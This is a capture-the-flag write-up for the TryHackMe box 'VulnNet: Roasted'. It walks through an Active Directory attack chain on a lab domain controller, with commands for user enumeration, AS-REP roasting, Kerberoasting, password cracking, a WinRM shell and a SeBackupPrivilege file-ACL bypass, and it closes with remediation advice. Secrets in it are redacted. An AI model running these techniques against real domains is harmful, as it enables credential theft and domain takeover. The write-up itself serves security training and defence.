# TryHackMe — VulnNet: Roasted

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy (plays harder — a long AD chain) |
| **OS** | Windows Server 2019 (Active Directory Domain Controller) |
| **Date** | 2026-12-10 |
| **Skills** | AD enumeration, Kerberos user enumeration, AS-REP Roasting, Kerberoasting, authenticated SMB re-enumeration, ACL enumeration (bloodyAD), credentials in a logon script, `SeBackupPrivilege` abuse |

> Flags, passwords and hashes are redacted, following TryHackMe's write-up guidelines.

## Summary

My second **Active Directory** box, and it is a pure "roasting" chain that starts with no credentials and ends as domain Administrator. The interesting part is the **privilege-escalation to root**: the obvious AD paths (DCSync, RBCD) are dead ends, and the real foothold to Administrator is a cleartext password sitting in a logon script — reachable only after re-enumerating SMB *with* a credential. The final flag is then locked behind a tailored ACL that even a local admin cannot read normally, so it has to be pulled with `SeBackupPrivilege`.

1. A full scan fingerprints a **Domain Controller**, domain `vulnnet-rst.local`.
2. **Anonymous SMB** exposes two non-default shares holding employee names. Turning those names into the domain's `initial-surname` username format and validating them with `kerbrute` yields four real accounts.
3. **AS-REP Roasting** gives `t-skid`'s hash, which cracks offline.
4. With `t-skid`, **Kerberoasting** gives the `enterprise-core-vn` service ticket, which also cracks.
5. `enterprise-core-vn` is in **Remote Management Users** → WinRM shell → **user flag**.
6. DCSync and a writable RBCD attribute both turn out to be dead ends. Re-enumerating SMB as `enterprise-core-vn` reveals that **NETLOGON** is now readable and contains `ResetPassword.vbs` with the **cleartext password of `a-whitehat`**.
7. `a-whitehat` is a **local admin** of the DC, but the root flag's ACL blocks even her. **`SeBackupPrivilege`** (via `robocopy /b`) bypasses the ACL → **root flag**.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -Pn -oN ports.txt <TARGET>
sudo nmap -p 53,88,135,139,389,445,464,3268,3269,5985 -sV -sC -Pn -oN serveis.txt <TARGET>
```

The open-port set is the signature of a **Domain Controller** (DNS + Kerberos + LDAP + SMB + kpasswd + WinRM). LDAP hands over the domain name:

```
389/tcp  ldap  Microsoft Windows Active Directory LDAP (Domain: vulnnet-rst.local)
DNS_Computer_Name: WIN-2BO8M1OE1M1.vulnnet-rst.local
```

AD authenticates against *names*, so resolve them locally first:

```bash
echo '<TARGET> vulnnet-rst.local WIN-2BO8M1OE1M1.vulnnet-rst.local WIN-2BO8M1OE1M1' | sudo tee -a /etc/hosts
```

## 2. Pre-authentication enumeration (no credentials)

**Anonymous SMB** — a null session is accepted and, unlike many DCs, two **non-default** shares are listed and readable:

```bash
smbclient -L //<TARGET> -N
#   VulnNet-Business-Anonymous
#   VulnNet-Enterprise-Anonymous
```

The files inside are "business" notes that leak four employee **full names**:

```
Alexa Whitehat · Jack Goldenhand · Tony Skid · Johnny Leet
```

**From names to usernames.** Names are not usernames — you need the domain's naming convention. `username-anarchy` generates candidates:

```bash
username-anarchy -i names.txt > users.txt
kerbrute userenum -d vulnnet-rst.local --dc <TARGET> users.txt
# → 0 valid
```

Zero valid does **not** mean "no users" — it means the format is wrong. This domain uses `initial-surname` with a **hyphen** (`a-whitehat`, `t-skid`…), which the default generator does not produce. Building that list by hand:

```bash
kerbrute userenum -d vulnnet-rst.local --dc <TARGET> users-hyphen.txt
# VALID: a-whitehat  j-goldenhand  t-skid  j-leet
```

> **Lesson:** when a tool returns 0 after running correctly, suspect the *input format* before concluding there is nothing there.

## 3. AS-REP Roasting → `t-skid`

An account with **Kerberos pre-authentication disabled** hands out a chunk encrypted with its password, with no login — crack it offline, no lockout risk:

```bash
impacket-GetNPUsers vulnnet-rst.local/ -usersfile users-hyphen.txt -no-pass -dc-ip <TARGET>
# $krb5asrep$23$t-skid@VULNNET-RST.LOCAL:<redacted>
john asrep.txt --wordlist=/usr/share/wordlists/rockyou.txt
# t-skid : <redacted>
```

## 4. Kerberoasting → `enterprise-core-vn`

AS-REP Roasting needs **no** credentials; **Kerberoasting** needs one valid credential and targets accounts that have an **SPN** (service accounts). With `t-skid` we request their service tickets:

```bash
impacket-GetUserSPNs vulnnet-rst.local/t-skid:'<redacted>' -dc-ip <TARGET> -request
# $krb5tgs$23$*enterprise-core-vn$VULNNET-RST.LOCAL$...<redacted>
john tgs.txt --wordlist=/usr/share/wordlists/rockyou.txt
# enterprise-core-vn : <redacted>
```

> **AS-REP vs Kerberoast:** AS-REP = no creds, targets accounts with *pre-auth disabled*. Kerberoast = needs a cred, targets accounts with an *SPN*. Both end in an offline crack.

## 5. User flag — WinRM

`enterprise-core-vn` is a member of **Remote Management Users**, so WinRM (5985) is open to it:

```bash
nxc smb <TARGET> -u enterprise-core-vn -p '<redacted>' --shares   # confirm access
evil-winrm -i <TARGET> -u enterprise-core-vn -p '<redacted>'
*Evil-WinRM* PS> type C:\Users\enterprise-core-vn\Desktop\user.txt   # <redacted>
```

## 6. Privilege escalation — the dead ends first

Honest account, because the dead ends teach more than the win:

- **DCSync** fails — `enterprise-core-vn` has no replication rights (`secretsdump -just-dc` returns `ERROR_DS_DRA_BAD_DN`, which is *not* access-denied: the account simply isn't a valid replication source). Confirmed against a freshly redeployed instance, so it is not a glitch.
- **ACL enumeration with `bloodyAD`** (lighter than standing up BloodHound) shows what the account can write:

```bash
bloodyAD --host <TARGET> -d vulnnet-rst.local -u enterprise-core-vn -p '<redacted>' get writable --detail
```

The only security-relevant writable attribute is `msDS-AllowedToActOnBehalfOfOtherIdentity` (**RBCD**) — but it is writable on **our own account**, not on the DC. RBCD requires writing it on the *target* resource, so writing it on yourself is useless. **A dangerous ACL on the wrong object is a decoy.** The easy ACL wins (`servicePrincipalName`, `msDS-KeyCredentialLink`, `member`) are all closed.

## 7. Privilege escalation — the real path

The miss that cost time: after getting `enterprise-core-vn` I jumped straight to DCSync and never **re-enumerated SMB with the new credential**. Authenticated, `NETLOGON` and `SYSVOL` are now readable (anonymous could not):

```bash
smbclient '//<TARGET>/NETLOGON' -U 'vulnnet-rst.local/enterprise-core-vn%<redacted>' -c 'recurse ON; ls'
#   ResetPassword.vbs
```

The logon script resets other users' passwords — and carries the credentials to do it **in cleartext**:

```vbscript
strUserNTName = "a-whitehat"
strPassword   = "<redacted>"
```

`a-whitehat` is a **local admin** of the DC:

```bash
nxc smb <TARGET> -u a-whitehat -p '<redacted>'
# ... (Pwn3d!)
```

## 8. Root flag — `SeBackupPrivilege`

A WinRM shell as `a-whitehat` has a *full* high-integrity token (a long `whoami /priv` list), yet reading the root flag is denied:

```powershell
type C:\Users\Administrator\Desktop\system.txt   # Access denied
```

Being in the Administrators group is not enough: the flag's **ACL** was tailored to allow only the `Administrator` account, not the group. But the token holds **`SeBackupPrivilege`**, which lets you open any file in *backup mode*, bypassing the ACL entirely. `robocopy /b` uses exactly that:

```powershell
robocopy /b "C:\Users\Administrator\Desktop" "C:\Temp" system.txt
type C:\Temp\system.txt   # <redacted>  → ROOT
```

> **Lesson:** a privilege is not applied automatically to a normal file open — you must use a tool that *invokes* it (here, backup semantics). "I'm admin" ≠ "I can read everything" when the ACL is custom.

## Attack chain

```
nmap -Pn → Domain Controller (vulnnet-rst.local)
   → anonymous SMB: two non-default shares → employee full names
   → initial-surname (hyphen!) format → kerbrute → 4 valid users
   → t-skid pre-auth disabled → AS-REP Roast → crack
   → t-skid → Kerberoast → enterprise-core-vn SPN ticket → crack
   → enterprise-core-vn ∈ Remote Management Users → WinRM → USER FLAG
   → DCSync (no rights) and RBCD (decoy, on self) = dead ends
   → re-enumerate SMB authenticated → NETLOGON readable
   → ResetPassword.vbs → cleartext password of a-whitehat
   → a-whitehat = local admin (Pwn3d) but flag ACL blocks the group
   → SeBackupPrivilege + robocopy /b → ROOT FLAG
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Employee data in anonymous SMB shares | Remove anonymous access; don't expose staff lists |
| Pre-auth disabled on `t-skid` | Enable Kerberos pre-auth on all accounts |
| Service account (`enterprise-core-vn`) with a crackable password | Long random passwords or gMSA for SPN accounts |
| **Cleartext credentials in a NETLOGON logon script** | Never hardcode passwords in scripts; NETLOGON is readable by every authenticated user |
| `a-whitehat` password reused / over-privileged | Least privilege; unique passwords |
| Highly privileged accounts holding `SeBackupPrivilege` unnecessarily | Restrict backup rights to dedicated backup accounts/servers |

## Lessons learned

- **0 results from a working tool = wrong input, not empty target.** The whole box was gated behind guessing the `initial-surname` hyphen format.
- **AS-REP vs Kerberoast.** One needs no creds (pre-auth off), the other needs a cred (SPN). Try AS-REP first, then roast with the first credential you crack.
- **Re-enumerate SMB the moment you own any account.** NETLOGON and SYSVOL open up once authenticated, and that is where the escalation password was.
- **Not every dangerous ACL is exploitable.** A writable RBCD attribute on *your own* object is a decoy; it has to be on the target resource.
- **`BAD_DN` ≠ access denied.** It told us DCSync genuinely wasn't the path, which saved a BloodHound yak-shave.
- **A privilege must be invoked.** `SeBackupPrivilege` + `robocopy /b` reads files an ordinary admin open cannot — admin group membership does not beat a tailored ACL, but the privilege does.
